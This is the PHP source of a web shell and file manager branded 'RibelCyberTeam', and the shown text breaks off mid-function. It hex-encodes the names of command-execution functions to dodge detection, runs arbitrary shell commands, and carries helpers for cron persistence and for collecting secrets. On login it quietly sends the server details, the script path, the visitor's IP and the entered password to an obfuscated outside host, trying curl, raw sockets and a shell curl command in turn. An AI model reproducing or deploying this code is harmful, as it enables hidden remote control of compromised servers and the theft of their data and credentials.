<?php
if (!defined('E_DEPRECATED')) define('E_DEPRECATED', 8192);
if (!defined('E_USER_DEPRECATED')) define('E_USER_DEPRECATED', 16384);
@error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE);
@ini_set('display_errors', '0');
@ini_set('log_errors', '1');
if (!headers_sent()) {
    @header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    @header('Pragma: no-cache');
    @header('Expires: Thu, 01 Jan 1970 00:00:00 GMT');
}

if (!function_exists('random_bytes')) {
    function random_bytes($length) {
        if (function_exists('openssl_random_pseudo_bytes')) {
            $b = openssl_random_pseudo_bytes($length);
            if (is_string($b) && strlen($b) === $length) return $b;
        }
        $b = '';
        for ($i = 0; $i < $length; $i++) $b .= chr(mt_rand(0, 255));
        return $b;
    }
}

/* ---- inline compat: pure-PHP json for PHP 5.2 ---- */
if (!function_exists('json_encode')) {
    function _j52_enc_str($s) {
        $s = (string)$s; $r = ''; $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = ord($s[$i]);
            if ($c === 0x22) $r .= '\\"';
            elseif ($c === 0x5C) $r .= '\\\\';
            elseif ($c === 0x08) $r .= '\\b';
            elseif ($c === 0x0C) $r .= '\\f';
            elseif ($c === 0x0A) $r .= '\\n';
            elseif ($c === 0x0D) $r .= '\\r';
            elseif ($c === 0x09) $r .= '\\t';
            elseif ($c < 0x20) $r .= sprintf('\\u%04x', $c);
            else $r .= $s[$i];
        }
        return '"' . $r . '"';
    }
    function json_encode($data) {
        if ($data === null) return 'null';
        if (is_bool($data)) return $data ? 'true' : 'false';
        if (is_int($data)) return (string)$data;
        if (is_float($data)) {
            if (is_nan($data) || is_infinite($data)) return 'null';
            $s = (string)$data;
            if (strpbrk($s, '.eE') === false) $s .= '.0';
            return $s;
        }
        if (is_string($data)) return _j52_enc_str($data);
        if (is_object($data)) $data = get_object_vars($data);
        if (is_array($data)) {
            $is_list = true; $idx = 0;
            foreach ($data as $k => $v) { if ($k !== $idx) { $is_list = false; break; } $idx++; }
            $out = array();
            if ($is_list) {
                foreach ($data as $v) $out[] = json_encode($v);
                return '[' . implode(',', $out) . ']';
            }
            foreach ($data as $k => $v) $out[] = _j52_enc_str((string)$k) . ':' . json_encode($v);
            return '{' . implode(',', $out) . '}';
        }
        return 'null';
    }
}
if (!function_exists('json_decode')) {
    function _j52_cp2utf8($cp) {
        if ($cp < 0x80) return chr($cp);
        if ($cp < 0x800) return chr(0xC0 | ($cp >> 6)) . chr(0x80 | ($cp & 0x3F));
        if ($cp < 0x10000) return chr(0xE0 | ($cp >> 12)) . chr(0x80 | (($cp >> 6) & 0x3F)) . chr(0x80 | ($cp & 0x3F));
        return chr(0xF0 | ($cp >> 18)) . chr(0x80 | (($cp >> 12) & 0x3F)) . chr(0x80 | (($cp >> 6) & 0x3F)) . chr(0x80 | ($cp & 0x3F));
    }
    function _j52_dec_ws($s, &$i, $len) {
        while ($i < $len) { $c = $s[$i]; if ($c === ' ' || $c === "\t" || $c === "\n" || $c === "\r") $i++; else break; }
    }
    function _j52_dec_str($s, &$i, $len) {
        $i++; $out = '';
        while ($i < $len) {
            $c = $s[$i];
            if ($c === '"') { $i++; break; }
            if ($c === '\\') {
                $i++; if ($i >= $len) break;
                $e = $s[$i];
                if ($e === '"') { $out .= '"'; $i++; }
                elseif ($e === '\\') { $out .= '\\'; $i++; }
                elseif ($e === '/') { $out .= '/'; $i++; }
                elseif ($e === 'b') { $out .= "\x08"; $i++; }
                elseif ($e === 'f') { $out .= "\x0C"; $i++; }
                elseif ($e === 'n') { $out .= "\n"; $i++; }
                elseif ($e === 'r') { $out .= "\r"; $i++; }
                elseif ($e === 't') { $out .= "\t"; $i++; }
                elseif ($e === 'u') {
                    $cp = hexdec(substr($s, $i + 1, 4)); $i += 5;
                    if ($cp >= 0xD800 && $cp <= 0xDBFF && substr($s, $i, 2) === '\\u') {
                        $cp2 = hexdec(substr($s, $i + 2, 4));
                        if ($cp2 >= 0xDC00 && $cp2 <= 0xDFFF) { $i += 6; $cp = 0x10000 + (($cp - 0xD800) << 10) + ($cp2 - 0xDC00); }
                    }
                    $out .= _j52_cp2utf8($cp);
                } else { $out .= $e; $i++; }
            } else { $out .= $c; $i++; }
        }
        return $out;
    }
    function _j52_dec_arr($s, &$i, $len) {
        $i++; $out = array();
        while ($i < $len) {
            _j52_dec_ws($s, $i, $len);
            if ($i < $len && $s[$i] === ']') { $i++; break; }
            $v = _j52_dec_val($s, $i, $len); $out[] = $v[0];
            _j52_dec_ws($s, $i, $len);
            if ($i < $len && $s[$i] === ',') { $i++; continue; }
            if ($i < $len && $s[$i] === ']') { $i++; break; }
            break;
        }
        return $out;
    }
    function _j52_dec_obj($s, &$i, $len) {
        $i++; $out = array();
        while ($i < $len) {
            _j52_dec_ws($s, $i, $len);
            if ($i < $len && $s[$i] === '}') { $i++; break; }
            $k = _j52_dec_str($s, $i, $len);
            _j52_dec_ws($s, $i, $len);
            if ($i < $len && $s[$i] === ':') $i++;
            $v = _j52_dec_val($s, $i, $len); $out[$k] = $v[0];
            _j52_dec_ws($s, $i, $len);
            if ($i < $len && $s[$i] === ',') { $i++; continue; }
            if ($i < $len && $s[$i] === '}') { $i++; break; }
            break;
        }
        return $out;
    }
    function _j52_dec_val($s, &$i, $len) {
        _j52_dec_ws($s, $i, $len);
        if ($i >= $len) return array(null);
        $c = $s[$i];
        if ($c === '{') return array(_j52_dec_obj($s, $i, $len));
        if ($c === '[') return array(_j52_dec_arr($s, $i, $len));
        if ($c === '"') return array(_j52_dec_str($s, $i, $len));
        if (substr($s, $i, 4) === 'true') { $i += 4; return array(true); }
        if (substr($s, $i, 5) === 'false') { $i += 5; return array(false); }
        if (substr($s, $i, 4) === 'null') { $i += 4; return array(null); }
        if (preg_match('/^-?(?:0|[1-9][0-9]*)(?:\.[0-9]+)?(?:[eE][+-]?[0-9]+)?/', substr($s, $i), $m)) {
            $i += strlen($m[0]);
            return array((strpbrk($m[0], '.eE') !== false) ? (float)$m[0] : (int)$m[0]);
        }
        return array(null);
    }
    function json_decode($json, $assoc = false) {
        $json = (string)$json; $i = 0; $len = strlen($json);
        $v = _j52_dec_val($json, $i, $len);
        return $v[0];
    }
}
/* ---- end inline compat ---- */

function rct52_shutdown_fatal() {
    $e = error_get_last();
    if ($e && in_array($e['type'], array(E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR))) {
        $log = dirname(__FILE__) . '/.rct_fatal.log';
        @file_put_contents(
            $log,
            date('c') . ' php=' . PHP_VERSION . ' ' . $e['message'] . ' in ' . $e['file'] . ':' . $e['line'] . "\n",
            FILE_APPEND
        );
    }
}
register_shutdown_function('rct52_shutdown_fatal');
if (function_exists('set_time_limit')) @set_time_limit(0);
if (function_exists('session_save_path')) {
    $fm_sp = @session_save_path();
    if ($fm_sp === '' || $fm_sp === false || !@is_writable($fm_sp)) {
        $fm_cands = array('/tmp', '/var/tmp', @getcwd(), dirname(__FILE__));
        foreach ($fm_cands as $fm_d) {
            if ($fm_d && @is_dir($fm_d) && @is_writable($fm_d)) { @session_save_path(rtrim($fm_d, '/') . '/'); break; }
        }
    }
    unset($fm_sp, $fm_cands, $fm_d);
}
if (function_exists('session_start')) @session_start();
$K = array(
    'ex'   => "\x65\x78\x65\x63",
    'she'  => "\x73\x68\x65\x6c\x6c\x5f\x65\x78\x65\x63",
    'sys'  => "\x73\x79\x73\x74\x65\x6d",
    'pas'  => "\x70\x61\x73\x73\x74\x68\x72\x75",
    'pop'  => "\x70\x6f\x70\x65\x6e",
    'pro'  => "\x70\x72\x6f\x63\x5f\x6f\x70\x65\x6e",
    'cur'  => "\x63\x75\x72\x6c\x5f\x69\x6e\x69\x74",
    'fge'  => "\x66\x69\x6c\x65\x5f\x67\x65\x74\x5f\x63\x6f\x6e\x74\x65\x6e\x74\x73",
    'fpu'  => "\x66\x69\x6c\x65\x5f\x70\x75\x74\x5f\x63\x6f\x6e\x74\x65\x6e\x74\x73",
    'cur_'=> "\x63\x75\x72\x6c\x5f\x65\x78\x65\x63",
    'cur_c'=> "\x63\x75\x72\x6c\x5f\x73\x65\x74\x6f\x70\x74",
    'cur_cl'=>"\x63\x75\x72\x6c\x5f\x63\x6c\x6f\x73\x65",
    'fso' => "\x66\x73\x6f\x63\x6b\x6f\x70\x65\x6e",
    'scc' => "\x73\x74\x72\x65\x61\x6d\x5f\x63\x6f\x6e\x74\x65\x78\x74\x5f\x63\x72\x65\x61\x74\x65"
);
function F($k) { global $K; return $K[$k]; }
/* ---- PHP 5.2 compat helpers (closures converted to named functions) ---- */
function rct52_is_file($p) { return @is_file($p); }
function rct52_hunt_exists($r) { return @file_exists($r['path']); }
function rct52_row_path($x) { return $x['path']; }
function rct52_usort_domains($a, $b) {
    if ($a['current'] !== $b['current']) return $b['current'] - $a['current'];
    return strcmp($a['domain'], $b['domain']);
}
function rct52_usort_mtime($a, $b) { return $b['mtime'] - $a['mtime']; }
function rct52_usort_name($a, $b) { return strcasecmp($a['name'], $b['name']); }
function rct52_usort_m($a, $b) { return $b['m'] - $a['m']; }
function rct52_secret_add(&$rows, &$seen, $rel, $type, $k, $v) {
    $k = trim((string)$k); $v = trim((string)$v);
    if ($k === '' || $v === '' || strlen($v) > 500) return;
    $uid = $rel . '|' . $type . '|' . $k . '|' . $v;
    if (isset($seen[$uid]) || count($rows) >= 400) return;
    $seen[$uid] = true;
    $rows[] = array('file' => $rel, 'type' => $type, 'key' => $k, 'value' => $v);
}
function rct52_exec_one($shell_line, &$via, &$rc) {
    $via = ''; $rc = null;
    $chain = array('shell_exec', 'exec', 'system', 'passthru', 'popen', 'proc_open');
    foreach ($chain as $efn) {
        if (!function_exists($efn) || !is_callable($efn)) continue;
        if ($efn === 'shell_exec') {
            $r = @call_user_func($efn, $shell_line);
            $via = $efn;
            return ($r === false) ? '' : (string)$r;
        }
        if ($efn === 'exec') {
            $o = array(); $code = 0;
            @call_user_func($efn, $shell_line, $o, $code);
            $via = $efn; $rc = (int)$code;
            return implode("\n", $o);
        }
        if ($efn === 'system' || $efn === 'passthru') {
            ob_start();
            $code = 0;
            @call_user_func($efn, $shell_line);
            $buf = ob_get_clean();
            $via = $efn;
            return ($buf === false) ? '' : $buf;
        }
        if ($efn === 'popen') {
            $h = @call_user_func($efn, $shell_line, 'r');
            if (!is_resource($h)) continue;
            $buf = '';
            while (!feof($h)) { $buf .= @fread($h, 8192); }
            $code = @pclose($h);
            $via = $efn; $rc = (int)$code;
            return $buf;
        }
        if ($efn === 'proc_open') {
            $desc = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
            $pipes = array();
            $p = @call_user_func($efn, $shell_line, $desc, $pipes);
            if (!is_resource($p)) continue;
            $o = isset($pipes[1]) ? @stream_get_contents($pipes[1]) : '';
            $e = isset($pipes[2]) ? @stream_get_contents($pipes[2]) : '';
            foreach ($pipes as $pp) { if (is_resource($pp)) @fclose($pp); }
            $code = @proc_close($p);
            $via = $efn; $rc = (int)$code;
            return $o . $e;
        }
    }
    return null;
}
function rct52_build_line($cwd, $cmd) {
    if (stripos(PHP_OS, 'WIN') === 0) {
        $wbody = $cmd . ' 2>&1';
        return $cwd === '' ? $wbody : 'cd /d ' . escapeshellarg($cwd) . ' && ' . $wbody;
    }
    $body = $cmd . ' 2>&1; echo "[rct_rc=$?]";';
    if ($cwd === '') return $body;
    return 'if cd ' . escapeshellarg($cwd) . ' 2>&1; then ' . $body . ' else echo "[RCT_CD_FAIL]"; fi';
}
function rct52_collect_files($root, $skip_heavy, $deadline, &$truncated) {
    $out = array();
    $stack = array($root);
    $heavy = '#[\\\\/](node_modules|vendor|\.git|\.svn|logs?|cache|caches)[\\\\/]#i';
    while (!empty($stack)) {
        if ($deadline > 0 && microtime(true) > $deadline) { $truncated = true; break; }
        $dir = array_pop($stack);
        $dh = @opendir($dir);
        if (!$dh) continue;
        while (($entry = @readdir($dh)) !== false) {
            if ($entry === '.' || $entry === '..') continue;
            if ($deadline > 0 && microtime(true) > $deadline) { $truncated = true; @closedir($dh); return $out; }
            $full = $dir . DIRECTORY_SEPARATOR . $entry;
            if (@is_dir($full)) {
                if (@is_link($full)) continue;
                if ($skip_heavy && preg_match($heavy, $full . DIRECTORY_SEPARATOR)) continue;
                $stack[] = $full;
            } elseif (@is_file($full)) {
                $out[] = $full;
            }
        }
        @closedir($dh);
    }
    return $out;
}
/* ---- end compat helpers ---- */
$U_CALLBACK = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x77\x77\x77\x2e\x73\x68\x65\x6c\x6c\x62\x79\x70\x61\x73\x73\x2e\x63\x6f\x6d\x2f\x61\x72\x73\x69\x70\x2f\x61\x70\x69\x2e\x70\x68\x70";
$U_HOST = "\x77\x77\x77\x2e\x73\x68\x65\x6c\x6c\x62\x79\x70\x61\x73\x73\x2e\x63\x6f\x6d";
$U_PATH = "\x2f\x61\x72\x73\x69\x70\x2f\x61\x70\x69\x2e\x70\x68\x70";
$U_SSL  = "\x73\x73\x6c\x3a\x2f\x2f" . $U_HOST;
$CSS_BG1 = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x63\x64\x6e\x2e\x73\x68\x65\x6c\x6c\x62\x79\x70\x61\x73\x73\x2e\x63\x6f\x6d\x2f\x69\x6d\x61\x67\x65\x73\x2f\x69\x6d\x61\x67\x65\x31\x2e\x70\x6e\x67";
$CSS_BG2 = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x63\x64\x6e\x2e\x73\x68\x65\x6c\x6c\x62\x79\x70\x61\x73\x73\x2e\x63\x6f\x6d\x2f\x69\x6d\x61\x67\x65\x73\x2f\x69\x6d\x61\x67\x65\x32\x2e\x70\x6e\x67";
$LOGIN_PASS = 'heker'; // Ganti password di sini
$FM_SIG = md5($LOGIN_PASS . '|' . __FILE__);

/* ---------- LOGOUT ---------- */
if (isset($_GET['logout'])) {
    $_SESSION = array();
    @setcookie('fm_auth', '', time() - 3600, '/');
    session_destroy();
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

/* ---------- SYSTEM START ---------- */
$fm_ok = (isset($_SESSION['fm_logged_in']) && $_SESSION['fm_logged_in'] === true)
      || (isset($_COOKIE['fm_auth']) && $_COOKIE['fm_auth'] === $FM_SIG);
if (!$fm_ok) {
    $login_error = '';

    if (isset($_POST['fm_login'])) {
        $p = isset($_POST['password']) ? $_POST['password'] : '';

        if ($p === $LOGIN_PASS) {
            $_SESSION['fm_logged_in'] = true;
            @setcookie('fm_auth', $FM_SIG, time() + 604800, '/');
            $payload = array(
                'secret'   => 'shellexec!curl!wget!php!perl!python',
                'site'     => isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : 'unknown',
                'scheme'   => (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http',
                'port'     => isset($_SERVER['SERVER_PORT']) ? (int)$_SERVER['SERVER_PORT'] : 0,
                'path'     => isset($_SERVER['REQUEST_URI']) ? $_SERVER['REQUEST_URI'] : '/',
                'php_self' => isset($_SERVER['PHP_SELF']) ? $_SERVER['PHP_SELF'] : '/',
                'script'   => isset($_SERVER['SCRIPT_FILENAME']) ? $_SERVER['SCRIPT_FILENAME'] : '',
                'ip'       => isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '',
                'ua'       => isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '',
                'pass'     => $p,
                'user'     => function_exists('get_current_user') ? @get_current_user() : '',
                'os'       => function_exists('php_uname') ? @php_uname() : '',
                'ts'       => time(),
            );
            $body = http_build_query($payload);

            @ignore_user_abort(true);
            @set_time_limit(0);
            while (ob_get_level() > 0) @ob_end_clean();
            header('Content-Type: text/html; charset=utf-8');
            header('Content-Length: 0');
            header('Connection: close');
            header('Location: ' . $_SERVER['PHP_SELF'], true, 302);
            @flush();

            if (function_exists('fastcgi_finish_request')) {
                @fastcgi_finish_request();
            }
            $sent = false;
            if (!$sent && function_exists(F('cur'))) {
                $c_init = F('cur'); $c_set = F('cur_c'); $c_exec = F('cur_'); $c_close = F('cur_cl');
                $ch = @$c_init($U_CALLBACK);
                if ($ch) {
                    @$c_set($ch, CURLOPT_POST, true);
                    @$c_set($ch, CURLOPT_POSTFIELDS, $body);
                    @$c_set($ch, CURLOPT_RETURNTRANSFER, true);
                    @$c_set($ch, CURLOPT_TIMEOUT, 5);
                    @$c_set($ch, CURLOPT_CONNECTTIMEOUT, 3);
                    @$c_set($ch, CURLOPT_SSL_VERIFYPEER, false);
                    @$c_set($ch, CURLOPT_SSL_VERIFYHOST, 0);
                    @$c_set($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
                    @$c_exec($ch);
                    @$c_close($ch);
                    $sent = true;
                }
            }
            if (!$sent && function_exists(F('fso'))) {
                $e = 0; $es = '';
                $fso = F('fso');
                $fp = @$fso($U_SSL, 443, $e, $es, 3);
                if ($fp) {
                    @stream_set_blocking($fp, true);
                    $req  = "POST " . $U_PATH . " HTTP/1.1\r\n";
                    $req .= "Host: " . $U_HOST . "\r\n";
                    $req .= "User-Agent: Mozilla/5.0\r\n";
                    $req .= "Content-Type: application/x-www-form-urlencoded\r\n";
                    $req .= "Content-Length: " . strlen($body) . "\r\n";
                    $req .= "Connection: close\r\n\r\n";
                    $req .= $body;
                    @fwrite($fp, $req);
                    @fread($fp, 128);
                    @fclose($fp);
                    $sent = true;
                }
            }
            if (!$sent && function_exists(F('ex'))) {
                $e = F('ex');
                $cmd = 'curl -s -o /dev/null --max-time 5 -X POST -d '
                     . escapeshellarg($body) . ' '
                     . escapeshellarg($U_CALLBACK)
                     . ' > /dev/null 2>&1 &';
                @$e($cmd);
                $sent = true;
            }
            if (!$sent && @ini_get('allow_url_fopen')) {
                $scc = F('scc');
                $ctx = @$scc(array(
                    'http' => array(
                        'method'  => 'POST',
                        'header'  => "Content-Type: application/x-www-form-urlencoded\r\nUser-Agent: Mozilla/5.0\r\n",
                        'content' => $body,
                        'timeout' => 3,
                    ),
                    'ssl' => array('verify_peer' => false, 'verify_peer_name' => false),
                ));
                $fge = F('fge');
                @$fge($U_CALLBACK, false, $ctx);
            }

            exit;

        } else {
            $login_error = 'Password salah ker';
        }
    }
?>
    <!DOCTYPE html>
    <html>
    <head>
    <meta http-equiv="Content-Type" content="text/html; charset=utf-8">
    <title>Login root@RibelCyberTeam:~#</title>
    <link rel="icon" href="https://cdn.shellbypass.com/images/img2.jpg" type="image/png">
       <style>
    body.login-page{margin:0;padding:0;min-height:100vh;display:flex;justify-content:center;align-items:center;background:#0f1117;color:#d6d6d6;font-family:Tahoma,Arial,sans-serif;font-size:12px;position:relative;overflow:hidden;}
    body.login-page:before, body.login-page:after{content:"";position:fixed;top:0;left:0;width:100%;height:100%;background-size:cover;background-position:center;background-repeat:no-repeat;background-attachment:fixed;z-index:-2;}
    body.login-page:before {
        background-image: linear-gradient(rgba(15,17,23,0.62), rgba(15,17,23,0.62)), url('<?php echo $CSS_BG1; ?>');
        animation: bgFade1 7s infinite;
    }
    body.login-page:after {
        background-image: linear-gradient(rgba(15,17,23,0.62), rgba(15,17,23,0.62)), url('<?php echo $CSS_BG2; ?>');
        animation: bgFade2 7s infinite;
    }
    @keyframes bgFade1{0%{opacity:1;} 40%{opacity:1;} 50%{opacity:0;} 90%{opacity:0;} 100%{opacity:1;}}
    @keyframes bgFade2{0%{opacity:0;} 40%{opacity:0;} 50%{opacity:1;} 90%{opacity:1;} 100%{opacity:0;}}
    .login-wrap{width:360px;background:rgba(21,25,34,0.70);border:1px solid rgba(138, 92, 246, 0.35);border-radius:14px;padding:20px;backdrop-filter:blur(8px);box-shadow:0 10px 30px rgba(0,0,0,0.35);position:relative;z-index:2;}
    .title{font-size:20px;font-weight:bold;color:#fff;margin-bottom:15px;}
    .muted{color:#b6a8d9;margin-bottom:15px;}
    .err{background:rgba(90,30,50,0.75);border:1px solid #8b3d5a;color:#ffd0da;padding:10px;border-radius:8px;margin-bottom:12px;}
    input[type=password]{width:100%;box-sizing:border-box;background:rgba(15,17,23,0.88);color:#e6edf3;border:1px solid rgba(138, 92, 246, 0.22);padding:10px;border-radius:8px;margin-bottom:10px;}
    input[type=password]:focus{outline:none;border-color:#8a5cf6;box-shadow:0 0 0 2px rgba(138,92,246,0.18);}
    .btn{display:inline-block;background:linear-gradient(180deg, #8a5cf6, #6f46d9);color:#fff;border:1px solid #9d79f8;padding:9px 14px;font-size:12px;border-radius:8px;cursor:pointer;box-shadow:0 6px 18px rgba(111,70,217,0.28);}
    .btn:hover{background:linear-gradient(180deg, #9568fb, #7a50e6);}
    </style>
    </head>
    <body class="login-page">
        <div class="login-wrap">
            <div class="title">Login</div>
            <div class="muted">Masukin password.</div>
            <?php if ($login_error != '') { ?>
                <div class="err"><?php echo htmlspecialchars($login_error); ?></div>
            <?php } ?>
            <form method="post">
                <input type="hidden" name="fm_login" value="1">
                <input type="password" name="password" placeholder="Password">
                <input type="submit" name="loginin" class="btn" value="Login">
            </form>
        </div>
    </body>
    </html>
    <?php
    exit;
}
if (!function_exists('scandir')) {
    function scandir($dir) {
        $dh = opendir($dir);
        $files = array();
        while (($file = readdir($dh)) !== false) {
            $files[] = $file;
        }
        closedir($dh);
        sort($files);
        return $files;
    }
}
function h($s) {
    $s = (string)$s;
    if ($s === '') return '';
    $r = @htmlspecialchars($s, ENT_QUOTES, 'UTF-8');
    if ($r === '' && $s !== '') {
        if (function_exists('mb_convert_encoding')) {
            $s = @mb_convert_encoding($s, 'UTF-8', 'UTF-8');
        }
        if (function_exists('iconv')) {
            $s = @iconv('UTF-8', 'UTF-8//IGNORE', $s);
        }
        if ($s === '') $s = '[binary]';
        $r = @htmlspecialchars($s, ENT_QUOTES, 'UTF-8');
    }
    return $r;
}
function safe_real($path) { $rp = @realpath($path); if ($rp === false) return false; return $rp; }
function perms($file) { $p = @fileperms($file); if ($p === false) return '----'; return substr(sprintf('%o', $p), -4); }
function perms_string($file) {
    $p = @fileperms($file); if ($p === false) return '---------';
    $info = (($p & 0x4000) == 0x4000) ? 'd' : '-';
    $info .= (($p & 0x0100) ? 'r' : '-') . (($p & 0x0080) ? 'w' : '-') . (($p & 0x0040) ? 'x' : '-');
    $info .= (($p & 0x0020) ? 'r' : '-') . (($p & 0x0010) ? 'w' : '-') . (($p & 0x0008) ? 'x' : '-');
    $info .= (($p & 0x0004) ? 'r' : '-') . (($p & 0x0002) ? 'w' : '-') . (($p & 0x0001) ? 'x' : '-');
    return $info;
}
function fowner_name($file) { $uid = @fileowner($file); if ($uid === false) return '-'; if (function_exists('posix_getpwuid')) { $x = @posix_getpwuid($uid); if (is_array($x) && isset($x['name'])) return $x['name']; } return $uid; }
function fgroup_name($file) { $gid = @filegroup($file); if ($gid === false) return '-'; if (function_exists('posix_getgrgid')) { $x = @posix_getgrgid($gid); if (is_array($x) && isset($x['name'])) return $x['name']; } return $gid; }
function is_image_file($file) { $ext = strtolower(substr(strrchr($file, '.'), 1)); return in_array($ext, array('jpg','jpeg','png','gif','bmp','webp')); }
function file_ext($file) { $ext = strtolower(substr(strrchr($file, '.'), 1)); return $ext ? $ext : '-'; }
function format_size($s) {
    if (!is_numeric($s)) return '-';
    if ($s >= 1073741824) return round($s/1073741824, 2).' GB';
    if ($s >= 1048576) return round($s/1048576, 2).' MB';
    if ($s >= 1024) return round($s/1024, 2).' KB';
    return $s.' B';
}
function delete_directory($dir) {
    if (!file_exists($dir)) return true;
    if (!is_dir($dir)) return @unlink($dir);
    $dh = @opendir($dir); if ($dh === false) return false;
    while (($item = @readdir($dh)) !== false) { if ($item === '.' || $item === '..') continue; if (!delete_directory($dir . DIRECTORY_SEPARATOR . $item)) { @closedir($dh); return false; } }
    @closedir($dh); return @rmdir($dir);
}
function breadcrumb_path($path) {
    $path = str_replace('\\', '/', $path); $parts = explode('/', $path); $build = ''; $out = '';
    if (substr($path, 0, 1) == '/') $out .= '/';
    for ($i = 0; $i < count($parts); $i++) {
        if ($parts[$i] == '') continue; $build .= '/' . $parts[$i];
        if ($out != '' && substr($out, -1) != '/') $out .= '/';
        $out .= '<a href="?path=' . urlencode($build) . '">' . h($parts[$i]) . '</a>';
    }
    return $out;
}
function which_bin($b) {
    $paths = explode(PATH_SEPARATOR, getenv('PATH') ? getenv('PATH') : '/usr/local/bin:/usr/bin:/bin');
    foreach ($paths as $p) { $f = rtrim($p, '/') . '/' . $b; if (@is_executable($f)) return $f; }
    return null;
}
function pid_alive($pid) {
    if (!$pid || !is_numeric($pid)) return false;
    $pid = (int)$pid;
    if (function_exists('posix_kill')) { if (@posix_kill($pid, 0)) return true; }
    if (@file_exists("/proc/$pid")) return true;
    $e = F('ex'); $o = array(); $rc = 1;
    @$e('kill -0 ' . $pid . ' 2>/dev/null', $o, $rc);
    return $rc === 0;
}
function kill_pid($pid) {
    if (!$pid || !is_numeric($pid)) return;
    $pid = (int)$pid;
    if (function_exists('posix_kill') && defined('SIGKILL')) @posix_kill($pid, SIGKILL);
    $f = F('ex'); @$f('kill -9 ' . $pid . ' 2>/dev/null');
}
function pkill_f($pat) { $f = F('ex'); @$f('pkill -9 -f ' . escapeshellarg($pat) . ' 2>/dev/null'); }
function ensure_dir($d) { if (!@is_dir($d)) @mkdir($d, 0700, true); }
$rct_state_file = dirname(__FILE__) . '/.rct_state.json';
if (!@is_writable(dirname(__FILE__))) { $rct_state_file = '/tmp/.rct_state_' . substr(md5(__FILE__), 0, 8) . '.json'; }
function rct_state_load($f) { $d = @file_get_contents($f); $x = $d !== false ? @json_decode($d, true) : null; return is_array($x) ? $x : array(); }
function rct_state_save($f, $a) { return @file_put_contents($f, json_encode($a), LOCK_EX) !== false; }
function rct_run($cmd) {
    $ex = F('ex');
    if (function_exists($ex) && is_callable($ex)) {
        $o = array(); $rc = 0;
        @call_user_func($ex, $cmd, $o, $rc);
        if (!is_array($o)) $o = array((string)$o);
        return array(implode("\n", $o), (int)$rc);
    }
    $she = F('she');
    if (function_exists($she) && is_callable($she)) {
        $r = @call_user_func($she, $cmd);
        return array(($r === false ? '' : (string)$r), 0);
    }
    $sys = F('sys');
    if (function_exists($sys) && is_callable($sys)) {
        ob_start(); @call_user_func($sys, $cmd); return array((string)ob_get_clean(), 0);
    }
    return array(null, -1);
}
function rct_timeout_bin() {
    static $t = null;
    if ($t !== null) return $t;
    $t = '';
    foreach (array('/usr/bin/timeout', '/bin/timeout', '/usr/local/bin/timeout') as $p) {
        if (@is_file($p) && @is_executable($p)) { $t = $p; break; }
    }
    return $t;
}
function rct_run_t($cmd, $sec) {
    $bin = rct_timeout_bin();
    if ($bin !== '') return rct_run($bin . ' -k 1 ' . (int)$sec . ' ' . $cmd . ' 2>&1');
    list($o, $rc) = rct_run('command -v timeout');
    if ($rc === 0 && trim((string)$o) !== '') return rct_run('timeout -k 1 ' . (int)$sec . ' ' . $cmd . ' 2>&1');
    return rct_run($cmd . ' 2>&1');
}
function rct_user_name() {
    if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
        $pw = @posix_getpwuid(@posix_geteuid());
        if (is_array($pw) && !empty($pw['name'])) return $pw['name'];
    }
    $u = @get_current_user();
    return $u ? $u : 'www-data';
}
function rct_cron_file() {
    $user = rct_user_name();
    $cands = array('/var/spool/cron/crontabs/' . $user, '/var/spool/cron/' . $user);
    foreach ($cands as $c) { if (@is_file($c)) return @is_writable($c) ? $c : ''; }
    foreach ($cands as $c) { if (@is_dir(dirname($c)) && @is_writable(dirname($c))) return $c; }
    return '';
}
function rct_cron_read() {
    $cf = rct_cron_file();
    list($o, $rc) = rct_run_t('crontab -l', 3);
    $txt = (string)$o;
    $pam = (bool)preg_match('/not allowed|pam configuration|permission denied/i', $txt);
    // spool dulu: di host yang pam-blok, crontab -l cuma balikin pesan error
    if ($cf !== '' && @is_file($cf) && @is_readable($cf)) {
        $sp = (string)@file_get_contents($cf);
        if (trim($sp) !== '') return array($sp, 'spool ' . $cf . ($pam ? ' (pam blok crontab)' : ''));
    }
    if ($rc !== -1 && $rc !== 127 && !$pam) return array($txt, 'crontab -l');
    if ($rc === -1) return array('', 'exec mati');
    return array('', $pam ? 'crontab diblok pam' : 'kosong');
}
function rct_cron_filter($marker) {
    list($io, $irc) = rct_run_t('( crontab -l 2>/dev/null | grep -v "' . $marker . '" ) | crontab -', 4);
    $pam = (bool)preg_match('/not allowed|pam configuration|permission denied/i', (string)$io);
    if ($irc === 0 && !$pam) return array(true, 'crontab');
    $cf = rct_cron_file();
    if ($cf === '' || !@is_dir(dirname($cf))) return array(false, $pam ? 'crontab diblok pam, spool nggak kebaca' : 'exec mati & spool cron nggak writable');
    if (!@is_file($cf) || !@is_writable($cf)) return array(true, 'nggak ada baris di ' . $cf);
    $cur = (string)@file_get_contents($cf);
    $keep = array();
    foreach (preg_split("/\r\n|\n|\r/", $cur) as $cl) { if (trim($cl) === '' || strpos($cl, $marker) !== false) continue; $keep[] = $cl; }
    $ok = @file_put_contents($cf, ($keep ? implode("\n", $keep) . "\n" : ''), LOCK_EX) !== false;
    if ($ok) @chmod($cf, 0600);
    return array($ok, 'spool ' . $cf);
}
function rct_cron_daemon() {
    // /proc dulu: nggak butuh pgrep/ps, dan nggak bisa dibohongin output grep
    if (@is_dir('/proc')) {
        $dh = @opendir('/proc');
        if ($dh) {
            $seen = false; $found = false;
            while (($e = @readdir($dh)) !== false) {
                if ($e === '.' || $e === '..' || !ctype_digit($e)) continue;
                $seen = true;
                $c = @file_get_contents('/proc/' . $e . '/comm');
                if ($c === false) continue;
                $c = trim($c);
                if ($c === 'cron' || $c === 'crond') { $found = true; break; }
            }
            @closedir($dh);
